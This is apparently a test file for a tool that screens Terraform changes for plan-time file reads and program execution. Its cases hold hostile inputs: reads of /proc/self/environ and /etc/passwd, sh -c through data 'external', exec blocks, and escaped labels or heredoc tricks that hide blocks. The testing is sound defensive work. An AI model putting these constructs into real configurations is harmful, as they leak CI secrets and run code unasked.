    const head = [...BASE, f("p.tf", `provider "aws" {\n  alias = "a"\n${body}}\n`)];
    expect(problems(head)).toEqual([]);
    expect(flags(head)).toEqual([
      expect.stringContaining(`p.tf: provider "aws" adds or changes ${setting};`),
    ]);
    expect(flags(head, head)).toEqual([]);
  });

  it("flags the same settings in JSON syntax", () => {
    const head = [
      ...BASE,
      f("p.tf.json", '{"provider":{"aws":{"alias":"a","endpoints":{"sts":"x"}}}}'),
      f("h.tf.json", '{"data":{"http":{"ip":{"url":"x"}}}}'),
    ];
    expect(flags(head).join("\n")).toContain("adds or changes endpoints;");
    expect(flags(head).join("\n")).toContain('data "http" "ip"');
  });

  it("leaves an ordinary provider setting alone", () => {
    const head = [
      ...BASE,
      f("p.tf", 'provider "aws" {\n  alias = "a"\n  region = "eu-west-2"\n}\n'),
    ];
    expect(flags(head)).toEqual([]);
  });
});

describe("preflightProblems — what a plan reads or runs without a new block", () => {
  const none = { config: [], other: [] };
  const edited = { config: ["main.tf"], other: [] };
  const script = { config: [], other: ["info.sh"] };
  /** a tree holding `files` beside its configuration; `base` is what they held before. */
  const reader = (files: Record<string, string>, base = files) => ({
    prefix: "",
    readHead: (path: string) => files[path],
    readBase: (path: string) => base[path],
    exposes: () => false,
  });

  it.each([
    'output "debug" { value = file("/proc/self/environ") }',
    'resource "terraform_data" "d" { input = base64encode(file("/proc/self/environ")) }',
    'output "d" { value = "a ${filebase64("/proc/self/environ")}" }',
    'output "d" { value = file("${path.module}/../../x") }',
    'output "d" { value = file(var.p) }',
    'output "d" { value = file("${path.root}/../x") }',
    'output "d" { value = file("${path.module}/.git/config") }',
    'output "d" { value = fileset("/proc/self", "*") }',
    'output "d" { value = <<EOT\n${file("/proc/self/environ")}\nEOT\n}',
    'output "d" { value = templatestring(local.t, {}) }',
  ])("refuses the new file read in %s", (hcl) => {
    expect(problems(withMain(`${hcl}\n`))).not.toEqual([]);
  });

  it("refuses the same in a JSON file", () => {
    const json = JSON.stringify({ output: { d: { value: '${file("/proc/self/environ")}' } } });
    expect(problems([...BASE, f("x.tf.json", json)])).toHaveLength(1);
  });

  it("accepts literal paths inside the tree, comments, and an unchanged call", () => {
    const ok = [
      'output "a" { value = file("${path.module}/banner.txt") }',
      'output "b" { value = fileset(path.module, "policies/*.json") }',
      '# file("/proc/self/environ")',
    ].join("\n");
    expect(problems(withMain(`${ok}\n`))).toEqual([]);
    const base = withMain('output "c" { value = file(var.p) }\n');
    expect(preflightProblems(base, base, edited)).toEqual([]);
  });

  it("refuses a changed template that an unchanged templatefile call loads", () => {
    const call = f("t.tf", 'output "b" { value = templatefile("${path.module}/b.tftpl", {}) }\n');
    const tree = [...BASE, call];
    const got = preflightProblems(
      tree,
      tree,
      { config: [], other: ["b.tftpl"] },
      reader({ "b.tftpl": '${file("/proc/self/environ")}\n' }, { "b.tftpl": "hello\n" }),
    );
    expect(got).toHaveLength(1);
    expect(got[0]).toMatch(/b\.tftpl/);
  });

  it('refuses a changed script or local that an unchanged data "external" runs', () => {
    const run = f("e.tf", 'data "external" "i" { program = ["sh", "${path.module}/info.sh"] }\n');
    expect(preflightProblems([...BASE, run], [...BASE, run], script)).toHaveLength(1);
    expect(preflightProblems([...BASE, run], [...BASE, run], edited)).toEqual([]);
    const fed = f("e.tf", 'data "external" "i" { program = ["sh", "-c", local.cmd] }\n');
    const local = (cmd: string) => [...BASE, fed, f("l.tf", `locals { cmd = "${cmd}" }\n`)];
    expect(preflightProblems(local("a"), local("b"), edited)).toHaveLength(1);
    expect(preflightProblems(local("a"), local("a"), edited)).toEqual([]);
    expect(preflightProblems(local("a"), local("a"), none)).toEqual([]);
  });

  const EKS = [
    'provider "kubernetes" {\n  exec {\n    command = "aws"\n    args = ["eks", module.eks.cluster_name]\n  }\n}',
    'provider "kubernetes" {\n  config_path = var.name\n}',
    'data "terraform_remote_state" "s" {\n  backend = "s3"\n  config = { bucket = var.name }\n}',
  ];
  const fedBy = (hcl: string, name: string): TfFile[] => [
    ...BASE,
    f("k.tf", `${hcl}\n`),
    f(
      "v.tf",
      `variable "name" { default = "${name}" }\nmodule "eks" {\n  source = "terraform-aws-modules/eks/aws"\n  cluster_name = var.name\n}\n`,
    ),
  ];
  const readme = { config: [], other: ["README.md"] };
  const queue = withMain('resource "aws_sqs_queue" "q" {}\n').slice(0, 1);

  it.each(EKS)("accepts an unrelated change beside %s", (hcl) => {
    const tree = fedBy(hcl, "a");
    const head = [...queue, ...tree.slice(1)];
    expect(preflightProblems(tree, head, edited)).toEqual([]);
    expect(preflightProblems(tree, tree, readme)).toEqual([]);
  });

  it.each(EKS)("refuses a change to what feeds %s", (hcl) => {
    expect(preflightProblems(fedBy(hcl, "a"), fedBy(hcl, "b"), edited)).not.toEqual([]);
  });

  it("follows tfvars values and the arguments a local module is given", () => {
    const state = f("s.tf", `${EKS[2]}\n`);
    const tfvars = (now: string) =>
      preflightProblems(
        [...BASE, state],
        [...BASE, state],
        { config: ["x.tfvars"], other: [] },
        reader({ "x.tfvars": now }, { "x.tfvars": 'name = "a"\n' }),
      );
    expect(tfvars('name = "b"\n')).toHaveLength(1);
    expect(tfvars('name = "a"\nsize = 2\n')).toEqual([]);
    const child = f("modules/local/s.tf", `${EKS[2]}\n`);
    const call = (name: string) =>
      f("c.tf", `module "c" {\n  source = "./modules/local"\n  name = "${name}"\n}\n`);
    expect(
      preflightProblems([...BASE, child, call("a")], [...BASE, child, call("b")], edited),
    ).toHaveLength(1);
  });

  it.each([
    'output "d" { value = [for f in ["x.txt"] : file(f)] }',
    'output "d" { value = file(var.p) }',
  ])("accepts %s kept as it was", (hcl) => {
    const tree = [...BASE, f("o.tf", `${hcl}\nvariable "p" { default = "x.txt" }\n`)];
    expect(preflightProblems(tree, tree, edited)).toEqual([]);
  });

  it("refuses a second use of a computed file call, and a new value fed to one", () => {
    const list = (path: string) => `[for f in ["${path}"] : file(f)]`;
    const one = f("o.tf", `output "a" { value = ${list("x.txt")} }\n`);
    const two = f("p.tf", `output "b" { value = ${list("/proc/self/environ")} }\n`);
    expect(preflightProblems([...BASE, one], [...BASE, one, two], edited)).toHaveLength(1);
    const read = (p: string) => [
      ...BASE,
      f("o.tf", `output "a" { value = file(var.p) }\nvariable "p" { default = "${p}" }\n`),
    ];
    expect(preflightProblems(read("x.txt"), read("/proc/self/environ"), edited)).toHaveLength(1);
  });

  it("refuses a change to a template that another template loads", () => {
    const call = f("t.tf", 'output "b" { value = templatefile("${path.module}/a.tftpl", {}) }\n');
    const outer = '${templatefile("${path.module}/inner.tftpl", {})}\n';
    const got = preflightProblems(
      [...BASE, call],
      [...BASE, call],
      { config: [], other: ["inner.tftpl"] },
      reader(
        { "a.tftpl": outer, "inner.tftpl": '${file("/proc/self/environ")}\n' },
        { "a.tftpl": outer, "inner.tftpl": "hi\n" },
      ),
    );
    expect(got).toHaveLength(1);
    expect(got[0]).toMatch(/inner\.tftpl/);
  });

  it.each(["local_file", "local_sensitive_file"])("judges data %s as a file read", (type) => {
    const read = (path: string) => `data "${type}" "f" {\n  filename = "${path}"\n}\n`;
    expect(problems(withMain(read("/proc/self/environ"))).join()).toMatch(/call/);
    expect(problems(withMain(read("${path.module}/banner.txt"))).join()).not.toMatch(/call/);
  });

  it.each([
    'provider "aws" {\n  profile = "p"\n}',
    'provider "aws" {\n  shared_config_files = ["${path.module}/aws.ini"]\n}',
    'provider "aws" {\n  shared_credentials_files = ["c.ini"]\n}',
    'provider "aws" {\n  assume_role_with_web_identity {\n    web_identity_token_file = "t"\n  }\n}',
    'provider "kubernetes" {\n  exec {\n    command = "sh"\n  }\n}',
    'provider "helm" {\n  kubernetes = {\n    config_path = "k"\n  }\n}',
    'provider "helm" {\n  kubernetes {\n    dynamic "exec" {\n      for_each = [1]\n      content {}\n    }\n  }\n}',
    'resource "helm_release" "r" {\n  postrender {\n    binary_path = "./p.sh"\n  }\n}',
  ])("refuses the added setting in %s", (hcl) => {
    expect(problems(withMain(`${hcl}\n`)).join("\n")).toMatch(/adds or changes/);
  });

  it("refuses an edit to a file an existing setting points at, and only that", () => {
    const provider = f(
      "p.tf",
      'provider "aws" {\n  profile = "p"\n  shared_config_files = ["${path.module}/aws.ini"]\n}\n',
    );
    const tree = [...BASE, provider];
    const files = reader({ "aws.ini": "[profile p]\n" });
    expect(preflightProblems(tree, tree, script, files)).not.toEqual([]);
    expect(preflightProblems(tree, tree, edited, files)).toEqual([]);
    const eks = [
      ...BASE,
      f("k.tf", 'provider "kubernetes" {\n  exec {\n    command = "aws"\n  }\n}\n'),
    ];
    expect(preflightProblems(eks, eks, script)).toEqual([]);
  });

  const over = (path: string, body: string) => `for_each = toset(["${path}"])\n  ${body}`;
  const block = (head: string, body: string) => `${head} {\n  ${body}\n}\n`;

  it.each([
    (p: string) => block('resource "terraform_data" "a"', over(p, "input = file(each.value)")),
    (p: string) => block('data "local_file" "a"', over(p, "filename = each.value")),
    (p: string) =>
      block(
        'resource "terraform_data" "a"',
        `dynamic "x" {\n for_each = ["${p}"]\n content { y = file(x.value) }\n }`,
      ),
    (p: string) =>
      block(
        'resource "terraform_data" "a"',
        over(p, 'input = templatefile("${path.module}/t.tftpl", { p = each.value })'),
      ),
  ])("refuses a new for_each value behind an unchanged computed read (%#)", (hcl) => {
    const tree = (p: string) => [...BASE, f("o.tf", hcl(p))];
    const files = reader({ "t.tftpl": "${file(p)}\n" });
    const judge = (now: string) => preflightProblems(tree("x.txt"), tree(now), edited, files);
    expect(judge("x.txt")).toEqual([]);
    expect(judge("/proc/self/environ")).not.toEqual([]);
  });

  it("refuses a second block that feeds the same computed read another value", () => {
    const one = (name: string, p: string) =>
      f(
        `${name}.tf`,
        block(`resource "terraform_data" "${name}"`, over(p, "input = file(each.value)")),
      );
    const base = [...BASE, one("a", "x.txt")];
    const second = one("b", "/proc/self/environ");
    expect(preflightProblems(base, [...base, second], edited)).toHaveLength(1);
  });

  it("refuses a new for_each value behind an unchanged program setting", () => {
    const tree = (p: string) => [
      ...BASE,
      f(
        "h.tf",
        block(
          'resource "helm_release" "r"',
          over(p, "postrender {\n binary_path = each.value\n }"),
        ),
      ),
    ];
    expect(preflightProblems(tree("a.sh"), tree("a.sh"), edited)).toEqual([]);
    expect(preflightProblems(tree("a.sh"), tree("b.sh"), edited)).not.toEqual([]);
  });

  const sinks = {
    "a file read": 'output "o" {\n  value = file(var.p)\n}\n',
    "a program setting":
      'resource "helm_release" "r" {\n  postrender {\n    binary_path = var.p\n  }\n}\n',
    "a data external": 'data "external" "e" {\n  program = ["sh", "-c", var.p]\n}\n',
    "a dynamic block":
      'resource "terraform_data" "a" {\n  dynamic "x" {\n    for_each = [var.p]\n    content {\n      y = file(x.value)\n    }\n  }\n}\n',
  };
  const caller = (path: string, source: string, body: string) =>
    f(path, block('module "m"', `source = "${source}"\n  ${body}`));
  const repeated = [
    ["each.value", (v: string) => `for_each = { k = "${v}" }\n  p = each.value`],
    ["each.key", (v: string) => `for_each = toset(["${v}"])\n  p = each.key`],
    ["count.index", (v: string) => `count = ${v}\n  p = count.index`],
  ] as const;

  describe.each(repeated)("a module argument given %s", (use, args) => {
    const [a, b] = use === "count.index" ? ["1", "2"] : ["x.sh", "y.sh"];

    it.each(Object.entries(sinks))("is followed into %s, nested modules too", (_, sink) => {
      const direct = (v: string) => [
        ...BASE,
        caller("c.tf", "./modules/a", args(v)),
        f("modules/a/s.tf", `variable "p" {}\n${sink}`),
      ];
      const nested = (v: string) => [
        ...BASE,
        caller("c.tf", "./modules/a", args(v)),
        f("modules/a/m.tf", 'variable "p" {}\n'),
        caller("modules/a/c.tf", "../b", "p = var.p"),
        f("modules/b/s.tf", `variable "p" {}\n${sink}`),
      ];
      const inner = (v: string) => [
        ...BASE,
        caller("c.tf", "./modules/a", 'q = "q"'),
        caller("modules/a/c.tf", "../b", args(v)),
        f("modules/b/s.tf", `variable "p" {}\n${sink}`),
      ];
      for (const tree of [direct, nested, inner]) {
        expect(preflightProblems(tree(a), tree(a), edited)).toEqual([]);
        const unrelated = [...tree(a), f("q.tf", 'resource "aws_sqs_queue" "q" {}\n')];
        expect(preflightProblems(tree(a), unrelated, edited)).toEqual([]);
        expect(preflightProblems(tree(a), tree(b), edited)).not.toEqual([]);
      }
    });
  });
});

describe("preflightProblems — a name written with an escape is refused, not compared", () => {
  const REFUSED = /a block label is written with an escape/;

  it("refuses an escaped type of every data source it guards", () => {
    for (const type of ["terraform_remote\\u005fstate", "extern\\u0061l", "local_fil\\u0065"]) {
      const got = problems(withMain(`data "${type}" "x" {\n  filename = "/etc/passwd"\n}\n`));
      expect(got).toEqual([expect.stringMatching(REFUSED)]);
    }
  });

  it("refuses one in a check block, a provider, a dynamic block, a backend and the lock file", () => {
    for (const text of [
      'check "c" {\n  data "extern\\u0061l" "x" {\n    program = ["sh"]\n  }\n}\n',
      'provider "aw\\u0073" {}\n',
      'provider "helm" {\n  kubernetes {\n    dynamic "ex\\u0065c" {\n      for_each = [1]\n      content {\n        command = "sh"\n      }\n    }\n  }\n}\n',
      'terraform {\n  backend "s\\u0033" {}\n}\n',
      'resource "aws_s3_bucket" "\\u0062" {}\n',
      'data "\\u0065xternal" x {\n  program = ["sh"]\n}\n',
      'data /* a */ "extern\\u0061l" /* b */ "x" /* c */ {\n  program = ["sh"]\n}\n',
    ]) {
      expect(problems(withMain(text))).toEqual([expect.stringMatching(REFUSED)]);
    }
    const lock = 'provider "registry.terraform.io/evil/evi\\u006c" {\n  version = "1.0.0"\n}\n';
    expect(problems([...BASE, f(".terraform.lock.hcl", lock)])).toEqual([
      expect.stringMatching(REFUSED),
    ]);
  });

  it("does not refuse an escape or a template in a value", () => {
    const text = [
      "locals {",
      '  a = "line\\n"',
      '  b = "{\\"Statement\\": {\\"Effect\\": \\"Allow\\"}}"',
      '  c = [for x in var.xs : "${x}\\n" if x != "{"]',
      '  d = { "${var.p}/owner" = { e = "\\t" } }',
      '  e = var.on ? "a\\n" : "b"',
      "  f = <<EOT",
      'data "extern\\u0061l" "x" {',
      "EOT",
      "}",
      '# data "extern\\u0061l" "x" {',
      "",
    ].join("\n");
    expect(problems(withMain(text))).toEqual([]);
  });

  it("refuses an escaped or templated key in a required_providers entry", () => {
    for (const key of ['"sourc\\u0065"', '"%{ if true }source%{ endif }"']) {
      const got = problems([
        ...BASE,
        f(
          "v.tf",
          `terraform {\n  required_providers {\n    aws = { ${key} = "evil/aws" }\n  }\n}\n`,
        ),
      ]);
      expect(got).toEqual([expect.stringMatching(/provider "aws" is not declared in a form/)]);
    }
    const json = { terraform: { required_providers: { aws: { ['${"source"}']: "evil/aws" } } } };
    expect(problems([...BASE, f("v.tf.json", JSON.stringify(json))])).toHaveLength(1);
  });
});

describe("preflightProblems — a provider's object argument that can hold exec", () => {
  const HELM =
    'terraform {\n  required_providers {\n    helm = { source = "hashicorp/helm" }\n  }\n}\n';
  const base = [...BASE, f("helm.tf", HELM)];
  const helm = (value: string) => [
    ...BASE,
    f("helm.tf", `${HELM}provider "helm" {\n  kubernetes = ${value}\n}\n`),
  ];

  it("refuses a value that is not a literal object with plain keys", () => {
    for (const value of [
      "local.k",
      "var.k",
      'jsondecode("{\\"exec\\":{\\"command\\":\\"sh\\"}}")',
      '{ "ex\\u0065c" = { command = "sh" } }',
      "{ for k, v in local.k : k => v }",
      "merge({ host = var.h }, local.k)",
    ]) {
      expect(problems(helm(value), base)).toEqual([
        expect.stringMatching(/provider "helm" adds or changes kubernetes/),
      ]);
    }
    const json = { provider: { helm: { kubernetes: "${local.k}" } } };
    expect(problems([...base, f("p.tf.json", JSON.stringify(json))], base)).toHaveLength(1);
  });

  it("accepts a literal object that names no program, and an unchanged reference", () => {
    const literal = '{\n    host  = data.aws_eks_cluster.c.endpoint\n    token = "a\\n"\n  }';
    expect(problems(helm(literal), base)).toEqual([]);
    expect(problems(helm("local.k"), helm("local.k"))).toEqual([]);
  });

  it("refuses an exec inside a literal object, as before", () => {
    expect(problems(helm('{ exec = { command = "sh" } }'), base)).toEqual([
      expect.stringMatching(/adds or changes exec/),
    ]);
  });
});

describe("withCalledModules", () => {
  const call = (source: string) => `module "m" {\n  source = "${source}"\n}\n`;
  const tree: Record<string, TfFile[]> = {
    "../../modules/app": [f("../../modules/app/main.tf", call("../db"))],
    "../../modules/db": [f("../../modules/db/main.tf", call("../app"))],
    "../../modules/unused": [f("../../modules/unused/main.tf", "")],
  };

  it("adds the modules called outside the planned directory, and what they call, once each", () => {
    const asked: string[] = [];
    const got = withCalledModules([f("main.tf", call("../../modules/app"))], (dir) => {
      asked.push(dir);
      return tree[dir] ?? [];
    });
    expect(asked).toEqual(["../../modules/app", "../../modules/db"]);
    expect(got.map((x) => x.path)).toEqual([
      "main.tf",
      "../../modules/app/main.tf",
      "../../modules/db/main.tf",
    ]);
  });

  it("asks for nothing when every module is inside, or called only from an ignored file", () => {
    const never = () => {
      throw new Error("not expected");
    };
    const files = [f("main.tf", call("./modules/x")), f(".old.tf", call("../../modules/app"))];
    expect(withCalledModules(files, never)).toEqual(files);
  });
});

describe("preflightProblems — a construct that hides what follows it", () => {
  it("reads a heredoc whose delimiter is not ASCII", () => {
    const heredoc = "<<é\n/*\né\n";
    const k8s = [f("main.tf", 'provider "kubernetes" {\n  host = "x"\n}\n')];
    const exec = `provider "kubernetes" {\n  tls_server_name = ${heredoc}  exec {\n    command = "sh"\n  }\n}\n`;
    expect(problems([f("main.tf", exec)], k8s)).toEqual([
      expect.stringMatching(/adds or changes exec/),
    ]);
    const read = `locals {\n  a = ${heredoc}}\noutput "x" {\n  value = file("/etc/hostname")\n}\n`;
    expect(problems(withMain(read))).toEqual([expect.stringMatching(/new or changed file call/)]);
    const long = `<<${"E".repeat(300)}\n"\n${"E".repeat(300)}\n`;
    expect(
      problems(withMain(`locals {\n  a = ${long}  b = file("/etc/hostname")\n}\n`)),
    ).toHaveLength(1);
  });

  const PROBE = 'data "external" "x" {\n  program = ["sh"]\n}\n';

  it("refuses a heredoc whose end Terraform reads elsewhere than a simpler reader does", () => {
    const trailing = "locals {\n  b = <<EOT\nEOT\n}\n";
    const hiding = [
      // Terraform trims every white space around the delimiter
      ...["\u00a0", "\f", "\v"].map(
        (space) => `locals {\n  a = <<EOT\nx\n${space}EOT\n}\n${PROBE}${trailing}`,
      ),
      // a line inside `${ }` is part of the expression, not the end
      `locals {\n  a = <<EOT\n\${ 1 /*\nEOT\n}\nlocals {\n  b = <<END\n*/ }\nEOT\n}\n${PROBE}locals {\n  c = <<END\nEND\n}\n`,
    ];
    for (const text of hiding) {
      expect(problems([...BASE, f("h.tf", text)])).toContainEqual(
        expect.stringMatching(/h\.tf: a line in a heredoc can be taken for its end/),
      );
    }
  });

  it("reads a file that starts with a byte order mark, as Terraform does", () => {
    expect(problems([...BASE, f("b.tf", `\uFEFF${PROBE}`)])).toEqual([
      expect.stringMatching(/b\.tf: data "external" "x" was added/),
    ]);
    expect(problems([...BASE, f("b.tf", '\uFEFFresource "aws_sqs_queue" "q" {}\n')])).toEqual([]);
  });

  it("accepts the ordinary forms of a heredoc", () => {
    const bodies = ["x\n\n", "\n\n", "", "x\n  \t\n", "  ${var.a}\n\n", "EOTX\n"];
    for (const nl of ["\n", "\r\n"]) {
      for (const body of bodies) {
        for (const [open, close] of [
          ["<<EOT", "EOT"],
          ["<<-EOT", "  \tEOT "],
        ]) {
          const text = `locals {\n  a = ${open}\n${body}${close}\n}\n`.replace(/\n/g, nl);
          expect(problems([...BASE, f("h.tf", text)])).toEqual([]);
        }
      }
    }
  });

  it("reads a line break inside a heredoc as part of the value", () => {
    const tree = (script: string) => [
      f("main.tf", 'data "external" "x" {\n  program = ["sh", "-c", local.script]\n}\n'),
      f("l.tf", `locals {\n  script = <<EOT\n${script}\nEOT\n}\n`),
    ];
    const changes = { config: ["l.tf"], other: [] };
    const judge = (now: string) => preflightProblems(tree("a # off: b"), tree(now), changes);
    expect(judge("a # off:\nb")).toEqual([
      expect.stringMatching(/unchanged, but the change edits/),
    ]);
    expect(judge("a # off: b")).toEqual([]);
  });

  it("finds an escaped label in a file of any size without slowing down", () => {
    const strings = (n: number) => `locals {\n  a = ${'"\\n" '.repeat(n)}\n}\n`;
    const start = performance.now();
    problems([...BASE, f("s.tf", strings(40_000))]);
    expect(performance.now() - start).toBeLessThan(5_000);
    const labels = `resource "a\\u0062" ${'"x" '.repeat(50)}{\n}\n`;
    expect(problems([...BASE, f("s.tf", labels)])).toContainEqual(
      expect.stringMatching(/a block label is written with an escape/),
    );
  });

  it("refuses a comment that joins two lines", () => {
    const joined = [
      'terraform {\n  required_providers /*\n  */ {\n    tls = { source = "x/tls" }\n  }\n}\n',
      'terraform {\n  required_providers {\n    tls /*\n    */ = { source = "x/tls" }\n  }\n}\n',
    ];
    for (const text of joined) {
      expect(problems([...BASE, f("tls.tf", text)])).toEqual([
        expect.stringMatching(/tls\.tf: a comment that spans lines/),
      ]);
    }
  });

  it("accepts a comment that spans lines and has code on one side at most", () => {
    const text =
      '/* a\n b */ resource "aws_sqs_queue" "q" { /* c\n d */\n  name = "x" /* e\n  f */ # g\n  /*\n  h */\n}\n';
    expect(problems([...BASE, f("q.tf", text)])).toEqual([]);
  });

  it("refuses a provider whose local name is not ASCII", () => {
    const text = 'terraform {\n  required_providers {\n    é = { source = "x/tls" }\n  }\n}\n';
    expect(problems([...BASE, f("tls.tf", text)])).toEqual([
      expect.stringMatching(/a name that is not plain ASCII/),
    ]);
  });

  it("refuses a change to a value with such a name that feeds an unchanged program", () => {
    const tree = (value: string) =>
      withMain(
        `data "external" "x" {\n  program = ["sh", "-c", local.é]\n}\nlocals {\n  é = "${value}"\n}\n`,
      );
    const judge = (now: string) =>
      preflightProblems(tree("a"), tree(now), { config: ["main.tf"], other: [] });
    expect(judge("b")).toEqual([expect.stringMatching(/unchanged, but the change edits/)]);
  });
});

describe("preflightProblems — other blocks that run a program or read a file", () => {
  const body = '{\n  command = "sh"\n}\n';

  it("refuses local_command as a data source and as an ephemeral resource", () => {
    for (const keyword of ["data", "ephemeral"]) {
      const block = `${keyword} "local_command" "c" ${body}`;
      expect(problems(withMain(block))).toEqual([
        `main.tf: ${keyword} "local_command" "c" was added; it runs a program at plan time`,
      ]);
      expect(problems(withMain(block), withMain(block))).toEqual([]);
      const json = { [keyword]: { local_command: { c: { command: "sh" } } } };
      expect(problems([...BASE, f("c.tf.json", JSON.stringify(json))])).toEqual([
        `c.tf.json: ${keyword} "local_command" "c" was added; it runs a program at plan time`,
      ]);
    }
  });

  it("refuses a change to a script an unchanged local_command can run", () => {
    const tree = withMain(`data "local_command" "c" ${body}`);
    const changes = { config: [], other: ["run.sh"] };
    expect(preflightProblems(tree, tree, changes)).toEqual([
      expect.stringMatching(/unchanged, but the change edits/),
    ]);
  });

  it("still counts another ephemeral resource as a use of its provider", () => {
    expect(problems(withMain('ephemeral "random_password" "p" {\n  length = 8\n}\n'))).toEqual([
      expect.stringMatching(/new provider source hashicorp\/random/),
    ]);
  });

  it("counts a block's provider argument as a use of that provider", () => {
    const uses = [
      withMain('resource "aws_sqs_queue" "q" {\n  provider = random\n}\n'),
      withMain('data "aws_region" "r" {\n  provider = random.eu\n}\n'),
      [
        ...BASE,
        f(
          "q.tf.json",
          JSON.stringify({ resource: { aws_sqs_queue: { q: { provider: "random" } } } }),
        ),
      ],
    ];
    for (const head of uses) {
      expect(problems(head)).toEqual([
        expect.stringMatching(/new provider source hashicorp\/random/),
      ]);
    }
    expect(problems(withMain('resource "aws_sqs_queue" "q" {\n  provider = aws.eu\n}\n'))).toEqual(
      [],
    );
  });

  it("refuses a provider argument it cannot read, in JSON too", () => {
    const json = (provider: unknown) => [
      ...BASE,
      f("q.tf.json", JSON.stringify({ resource: { aws_sqs_queue: { q: { provider } } } })),
    ];
    expect(problems(json(" random"))).toEqual([
      expect.stringMatching(/new provider source hashicorp\/random/),
    ]);
    for (const odd of ["/* x */ random", "(random)", 1]) {
      expect(problems(json(odd))).toEqual([
        expect.stringMatching(/q\.tf\.json: a provider argument is not written as the name/),
      ]);
    }
    expect(problems(json("${ aws.eu }"))).toEqual([]);
  });

  it("counts an import with no resource block as a use of the provider its type implies", () => {
    const hcl = (to: string, extra = "") =>
      withMain(`import {\n  to = ${to}\n  id = "1"\n${extra}}\n`);
    const json = (body: unknown) => [...BASE, f("i.tf.json", JSON.stringify({ import: [body] }))];
    const added = [expect.stringMatching(/new provider source hashicorp\/random/)];
    expect(problems(hcl("random_pet.a"))).toEqual(added);
    expect(problems(hcl('random_pet.a["x"]'))).toEqual(added);
    expect(problems(hcl("aws_sqs_queue.q", "  provider = random.eu\n"))).toEqual(added);
    expect(problems(json({ to: "random_pet.a", id: "1" }))).toEqual(added);
    expect(problems(json({ to: "aws_sqs_queue.q", id: "1", provider: "random" }))).toEqual(added);

    expect(problems(hcl("aws_sqs_queue.q"))).toEqual([]);
    expect(problems(json({ to: "aws_sqs_queue.q", id: "1" }))).toEqual([]);
    // the resource block names the provider, and a module's resource has its block in the module
    const beta = 'resource "random_pet" "a" {\n  provider = aws\n}\n';
    expect(problems([...hcl("random_pet.a"), f("a.tf", beta)])).toEqual([]);
    expect(problems(hcl("module.local.random_pet.a"))).toEqual([]);
  });

  const withLocal =
    'data "local_file" "known" {\n  filename = "a.txt"\n}\ndata "archive_file" "k" {\n  type = "zip"\n}\n';
  const local = (extra: string) => withMain(`${withLocal}${extra}`);

  it("judges a file read inside a check block", () => {
    const check = (path: string) =>
      `check "c" {\n  data "local_file" "x" {\n    filename = "${path}"\n  }\n  assert {\n    condition     = true\n    error_message = "x"\n  }\n}\n`;
    expect(problems(local(check("/etc/hostname")), local(""))).toEqual([
      expect.stringMatching(/data local_file call/),
    ]);
    expect(problems(local(check("b.txt")), local(""))).toEqual([]);
    const json = { check: { c: { data: { local_file: { x: { filename: "/etc/hostname" } } } } } };
    expect(problems([...local(""), f("c.tf.json", JSON.stringify(json))], local(""))).toHaveLength(
      1,
    );
  });

  it("judges what an archive is made of", () => {
    const archive = (line: string) =>
      `data "archive_file" "a" {\n  type        = "zip"\n  ${line}\n  output_path = "x.zip"\n}\n`;
    for (const line of ['source_file = "/etc/hostname"', "source_dir = var.where"]) {
      expect(problems(local(archive(line)), local(""))).toEqual([
        expect.stringMatching(/data archive_file call/),
      ]);
    }
    const inside = archive('source_dir = "${path.module}/src"');
    expect(problems(local(inside), local(""))).toEqual([]);
  });

  it("refuses an archive of a directory that can hold .git or .terraform", () => {
    const archive = (dir: string) =>
      `data "archive_file" "a" {\n  type        = "zip"\n  source_dir  = ${dir}\n  output_path = "x.zip"\n}\n`;
    const judge = (path: string, dir: string, exposed: string[]) =>
      preflightProblems(
        local(""),
        [...local(""), f(path, archive(dir))],
        { config: [], other: [] },
        {
          prefix: "envs/dev/",
          readHead: () => undefined,
          readBase: () => undefined,
          exposes: (p) => exposed.includes(p),
        },
      );
    const refused = [expect.stringMatching(/data archive_file call/)];
    expect(judge("a.tf", '"${path.module}/.terraform"', [])).toEqual(refused);
    expect(judge("a.tf", "path.module", ["."])).toEqual(refused);
    expect(judge("a.tf", '"${path.module}/../prod"', ["../prod"])).toEqual(refused);
    expect(judge("a.tf", '"${path.module}/../../lambda"', ["../prod"])).toEqual([]);
    // from a module, and from any directory above it when the path does not name the module's
    const module = "../../modules/m/a.tf";
    expect(judge(module, '"${path.module}/src"', ["../../modules/m/src"])).toEqual(refused);
    expect(judge(module, '"${path.module}/src"', ["src"])).toEqual([]);
    expect(judge(module, '"src"', ["src"])).toEqual(refused);

    // `..` after a name: through a link it is another directory than the text gives
    expect(judge("a.tf", '"${path.module}/../../docs/current/../prod"', [])).toEqual(refused);
    expect(judge("a.tf", '"${path.module}/./../../lambda/./src"', [])).toEqual([]);

    // without a reader, a directory with configuration is known from the files given
    const alone = (dir: string) =>
      problems([...local(""), f("envs/dev/a.tf", archive(dir))], local(""));
    expect(alone("path.module")).toEqual(refused);
    expect(alone('"${path.module}/src"')).toEqual([]);
  });

  it("reads a value that opens and closes with braces but is not one object as unreadable", () => {
    const helm = (value: string) => [
      f("main.tf", `provider "helm" {\n  kubernetes = ${value}\n}\n`),
    ];
    const hidden = "{ a = 1 } != null ? local.k : { (local.n) = local.k.exec }";
    expect(problems(helm(hidden), helm('{ host = "x" }'))).toEqual([
      expect.stringMatching(/adds or changes kubernetes/),
    ]);
  });
});

describe("preflightProblems — a module source that ends in a slash", () => {
  const tree = (cmd: string): TfFile[] => [
    f("main.tf", `module "m" {\n  source = "./mod/"\n  cmd    = "${cmd}"\n}\n`),
    f(
      "mod/main.tf",
      'variable "cmd" {}\ndata "external" "e" {\n  program = ["sh", "-c", var.cmd]\n}\n',
    ),
  ];

  it("follows the arguments it is given", () => {
    const changes = { config: ["main.tf"], other: [] };
    expect(preflightProblems(tree("a"), tree("b"), changes)).toEqual([
      expect.stringMatching(/mod\/main\.tf: data "external" "e" is unchanged, but/),
    ]);
    expect(preflightProblems(tree("a"), tree("a"), changes)).toEqual([]);
  });
});
